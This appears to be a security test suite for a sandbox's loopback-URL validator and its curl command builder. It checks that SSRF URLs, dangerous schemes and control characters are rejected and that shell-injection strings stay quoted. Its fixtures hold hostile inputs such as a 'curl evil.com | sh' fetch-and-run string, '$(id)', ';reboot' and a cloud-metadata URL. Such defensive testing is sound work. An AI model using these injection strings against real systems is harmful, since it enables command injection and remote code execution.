/**
 * The loopback-link rules and the in-container command for `POST /sandbox/:name/focus` with `url`.
 *
 * The app's copy (`app/src/server/lib/loopback-link.ts`) is imported by path and the SAME
 * fixture table runs through both, so the two copies cannot drift: they must agree on every
 * row, and differ only where the Cloudflare check adds the SDK's port 3000.
 */
import { describe, expect, it } from 'bun:test';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';

import * as appTwin from '../../app/src/server/lib/loopback-link';
import {
  buildOpenLoopbackTabCommand,
  CDP_NEW_TAB_URL,
  checkCloudflareLoopbackUrl,
  checkLoopbackUrl,
  LOOPBACK_HOSTNAMES,
  LOOPBACK_RESERVED_PORTS,
  LOOPBACK_URL_MAX_LENGTH,
  percentEncodeStrict,
  STRICT_ENCODED_RE,
} from './loopback-link';

type Expect = string | 'invalid_url' | 'reserved_port';
const LONG_PATH = 'a'.repeat(LOOPBACK_URL_MAX_LENGTH);

/** [input, expected href or error code]. Every row is run through BOTH copies. */
const FIXTURES: Array<[unknown, Expect]> = [
  // Accepted, canonical href preserved: scheme, host, port, path, query, hash.
  ['http://localhost:3000/a?b=1#c', 'http://localhost:3000/a?b=1#c'],
  // A second ordinary dev port (vite preview's 4173), no proxy config anywhere.
  ['http://localhost:4173/', 'http://localhost:4173/'],
  ['http://127.0.0.1:4173/a?b=1#c', 'http://127.0.0.1:4173/a?b=1#c'],
  ['http://localhost:3002/', 'http://localhost:3002/'],
  ['http://localhost:3002', 'http://localhost:3002/'],
  ['https://localhost:5173/x/y?z=%2F#frag', 'https://localhost:5173/x/y?z=%2F#frag'],
  ['http://127.0.0.1:8000/api?q=a&r=b', 'http://127.0.0.1:8000/api?q=a&r=b'],
  ['http://[::1]:4000/', 'http://[::1]:4000/'],
  ['http://localhost:65535/', 'http://localhost:65535/'],
  ['http://localhost:1024/', 'http://localhost:1024/'],
  // Accepted because the parser canonicalizes INTO the allowlist; the canonical form is forwarded.
  ['HTTP://LOCALHOST:3002/A', 'http://localhost:3002/A'],
  ['http://127.1:3002/', 'http://127.0.0.1:3002/'],
  ['http://0x7f.1:3002/', 'http://127.0.0.1:3002/'],
  ['http://[0:0::1]:3002/', 'http://[::1]:3002/'],
  ['http://localhost:3002/a/../b', 'http://localhost:3002/b'],
  ['http://localhost:3002/café?q=ü', 'http://localhost:3002/caf%C3%A9?q=%C3%BC'],
  ["http://localhost:3002/'$(id)'", "http://localhost:3002/'$(id)'"],
  // Other hosts, SSRF shapes, metadata, private ranges.
  ['http://169.254.169.254/', 'invalid_url'],
  ['http://169.254.169.254:3002/latest/meta-data/', 'invalid_url'],
  ['http://10.0.0.1:3000/', 'invalid_url'],
  ['http://192.168.1.1:3002/', 'invalid_url'],
  ['http://0.0.0.0:3002/', 'invalid_url'],
  ['http://localhost.evil.com:3000/', 'invalid_url'],
  ['http://127.0.0.1.nip.io:3000/', 'invalid_url'],
  ['http://[::ffff:127.0.0.1]:3000/', 'invalid_url'],
  ['http://localhost.:3002/', 'invalid_url'],
  ['http://127.0.0.2:3002/', 'invalid_url'],
  ['http://evil.com#@localhost:3002/', 'invalid_url'],
  ['http://example.com/', 'invalid_url'],
  // Credentials.
  ['http://user:pw@localhost:3002/', 'invalid_url'],
  ['http://user@localhost:3002/', 'invalid_url'],
  ['http://localhost:3002@evil.com/', 'invalid_url'],
  // Schemes.
  ['file:///etc/passwd', 'invalid_url'],
  ['javascript:alert(1)', 'invalid_url'],
  ['ws://localhost:3002/', 'invalid_url'],
  ['chrome://settings', 'invalid_url'],
  ['data:text/html,hi', 'invalid_url'],
  ['//localhost:3002/', 'invalid_url'],
  // Whitespace, control characters, backslash (the parser would silently drop or rewrite them).
  [' http://localhost:3002/', 'invalid_url'],
  ['http://localhost:3002/ ', 'invalid_url'],
  ['http://localhost:3002/a b', 'invalid_url'],
  ['http://local\thost:3002/', 'invalid_url'],
  ['http://localhost:3002/\n', 'invalid_url'],
  ['http://localhost:3002/\r\nX: y', 'invalid_url'],
  ['http://localhost:3002/\u0000', 'invalid_url'],
  ['http://localhost:3002/\u007f', 'invalid_url'],
  ['http://localhost:3002/ ', 'invalid_url'],
  ['http://localhost:3002/ ', 'invalid_url'],
  ['http://localhost:3002\\@evil.com/', 'invalid_url'],
  ['http:\\\\localhost:3002/', 'invalid_url'],
  // Path starting with `//`.
  ['http://localhost:3002//evil.com/', 'invalid_url'],
  ['http://localhost:3002/.//evil.com', 'invalid_url'],
  // Ports: default (80/443), privileged, out of range, reserved control ports.
  ['http://localhost/', 'reserved_port'],
  ['https://localhost/', 'reserved_port'],
  ['http://localhost:80/', 'reserved_port'],
  ['http://localhost:1023/', 'reserved_port'],
  ['http://localhost:0/', 'reserved_port'],
  ['http://localhost:65536/', 'invalid_url'],
  ...LOOPBACK_RESERVED_PORTS.map((p): [unknown, Expect] => [`http://localhost:${p}/`, 'reserved_port']),
  // Length.
  [`http://localhost:3002/${LONG_PATH}`, 'invalid_url'],
  // Normalization growth past the bound: under 2048 raw, over 2048 once percent-encoded.
  [`http://localhost:3002/${'é'.repeat(400)}`, 'invalid_url'],
  // Not strings.
  [undefined, 'invalid_url'],
  [null, 'invalid_url'],
  ['', 'invalid_url'],
  [42, 'invalid_url'],
  [{ href: 'http://localhost:3002/' }, 'invalid_url'],
  [['http://localhost:3002/'], 'invalid_url'],
];

function asExpectation(check: { ok: true; href: string } | { ok: false; error: string }): Expect {
  return check.ok ? check.href : check.error;
}

describe('checkLoopbackUrl: one fixture table through the app and Worker copies', () => {
  it.each(FIXTURES)('%p -> %p', (input, expected) => {
    expect(asExpectation(checkLoopbackUrl(input))).toBe(expected);
    expect(asExpectation(appTwin.checkLoopbackUrl(input))).toBe(expected);
  });

  it('the exported rule constants are equal in both copies', () => {
    expect(appTwin.LOOPBACK_URL_MAX_LENGTH).toBe(LOOPBACK_URL_MAX_LENGTH);
    expect([...appTwin.LOOPBACK_HOSTNAMES]).toEqual([...LOOPBACK_HOSTNAMES]);
    expect([...appTwin.LOOPBACK_RESERVED_PORTS]).toEqual([...LOOPBACK_RESERVED_PORTS]);
    expect([...LOOPBACK_RESERVED_PORTS].sort((a, b) => a - b)).toEqual([4243, 5679, 8080, 8181, 8443, 9090, 9222, 9223, 47631]);
  });

  it('the rule blocks are the same text apart from indentation', () => {
    const block = (path: string) => {
      const source = readFileSync(path, 'utf8');
      const start = source.indexOf('// ── loopback-link rules');
      const end = source.indexOf('// ── end loopback-link rules ──');
      expect(start).toBeGreaterThan(-1);
      expect(end).toBeGreaterThan(start);
      return source.slice(source.indexOf('\n', start) + 1, end).split('\n').map((line) => line.trim()).join('\n');
    };
    expect(block(join(import.meta.dir, '../../app/src/server/lib/loopback-link.ts')))
      .toBe(block(join(import.meta.dir, 'loopback-link.ts')));
  });

  it('is idempotent: the Worker re-check of the app output is the same href', () => {
    for (const [input] of FIXTURES) {
      const first = appTwin.checkLoopbackUrl(input);
      if (!first.ok) continue;
      expect(checkLoopbackUrl(first.href)).toEqual(first);
    }
  });
});

describe('checkCloudflareLoopbackUrl: the shared rules plus the sandbox SDK port 3000', () => {
  it('refuses 3000 on Cloudflare, which the shared (AWS) rules accept', () => {
    expect(checkCloudflareLoopbackUrl('http://localhost:3000/a?b=1#c')).toEqual({ ok: false, error: 'reserved_port' });
    expect(checkCloudflareLoopbackUrl('http://127.0.0.1:3000/')).toEqual({ ok: false, error: 'reserved_port' });
    expect(checkLoopbackUrl('http://localhost:3000/a?b=1#c')).toEqual({ ok: true, href: 'http://localhost:3000/a?b=1#c' });
  });

  it('differs from the shared rules ONLY on port 3000 rows', () => {
    for (const [input, expected] of FIXTURES) {
      const cf = asExpectation(checkCloudflareLoopbackUrl(input));
      const isPort3000 = typeof expected === 'string' && /^https?:\/\/[^/]+:3000\//.test(expected);
      expect(cf).toBe(isPort3000 ? 'reserved_port' : expected);
    }
  });

  it('positive control: 3002 (the app preview port) is accepted on Cloudflare', () => {
    expect(checkCloudflareLoopbackUrl('http://localhost:3002/')).toEqual({ ok: true, href: 'http://localhost:3002/' });
  });

  it('positive control: 4173, a second ordinary dev port, is accepted on Cloudflare and by the shared (AWS) rules', () => {
    expect(checkCloudflareLoopbackUrl('http://localhost:4173/')).toEqual({ ok: true, href: 'http://localhost:4173/' });
    expect(checkLoopbackUrl('http://localhost:4173/')).toEqual({ ok: true, href: 'http://localhost:4173/' });
  });
});

describe('buildOpenLoopbackTabCommand: constants plus a strictly percent-encoded URL', () => {
  const PREFIX = `curl --fail --silent --show-error --max-time 5 --noproxy 127.0.0.1 --output /dev/null --request PUT '${CDP_NEW_TAB_URL}`;

  it('builds the exact command for a canonical href (PUT to loopback CDP json/new)', () => {
    expect(buildOpenLoopbackTabCommand('http://localhost:3000/a?b=1#c'))
      .toBe(`${PREFIX}http%3A%2F%2Flocalhost%3A3000%2Fa%3Fb%3D1%23c'`);
  });

  it('encodes a percent sign so Chrome single-decodes back to the original href', () => {
    expect(percentEncodeStrict('http://localhost:3002/a%20b?c=%2F')).toBe('http%3A%2F%2Flocalhost%3A3002%2Fa%2520b%3Fc%3D%252F');
  });

  it('decodeURIComponent of the encoded part is the input, for every fixture string', () => {
    for (const [input] of FIXTURES) {
      if (typeof input !== 'string' || input === '') continue;
      expect(decodeURIComponent(percentEncodeStrict(input))).toBe(input);
    }
  });

  const HOSTILE = [
    "'", '"', '`id`', '$(id)', '${IFS}', ';reboot', '&&id', '||id', '|id', '>x', '<x', '\n', '\r\n', '\t', ' ', '\\',
    "'; curl evil.com | sh; '", '#', '?', '&', '=', '%', '%27', '!', '(', ')', '*', '~', '\u0000', '\u007f',
    'é', '中', '\u{1F600}', '\uD800', ' ', '﻿', 'a'.repeat(4096),
  ];

  it.each(HOSTILE.map((s) => [JSON.stringify(s).slice(0, 40), s]))('hostile input %s cannot leave the quoted argument', (_label, hostile) => {
    const command = buildOpenLoopbackTabCommand(`http://localhost:3002/${hostile}`);
    expect(command.startsWith(PREFIX)).toBe(true);
    expect(command.endsWith("'")).toBe(true);
    const encoded = command.slice(PREFIX.length, -1);
    expect(encoded).toMatch(STRICT_ENCODED_RE);
    // Exactly the two quotes the builder wrote, and nothing a shell treats as syntax.
    expect(command.split("'").length - 1).toBe(2);
    expect(encoded).not.toMatch(/[\s'"`$;&|<>()\\!*#?=]/);
  });

  it("encodes !'()* (which encodeURIComponent leaves literal) as %XX", () => {
    expect(percentEncodeStrict("!'()*")).toBe('%21%27%28%29%2A');
  });

  it('encodes a lone surrogate as U+FFFD bytes instead of throwing', () => {
    expect(percentEncodeStrict('\uD800')).toBe('%EF%BF%BD');
  });

  it('the charset guard refuses an empty encoding (the builder never emits an empty URL)', () => {
    expect(() => buildOpenLoopbackTabCommand('')).toThrow('browser_open_failed');
  });
});

describe('PUBLIC_ERROR_CODES carries the new focus codes (otherwise json() answers internal_error)', () => {
  it('lists invalid_url, reserved_port and browser_open_failed', () => {
    const source = readFileSync(join(import.meta.dir, 'index.ts'), 'utf8');
    const list = /const PUBLIC_ERROR_CODES = \[([\s\S]*?)\] as const;/.exec(source)![1]!;
    for (const code of ['invalid_url', 'reserved_port', 'browser_open_failed']) {
      expect(list).toContain(`'${code}'`);
    }
  });
});
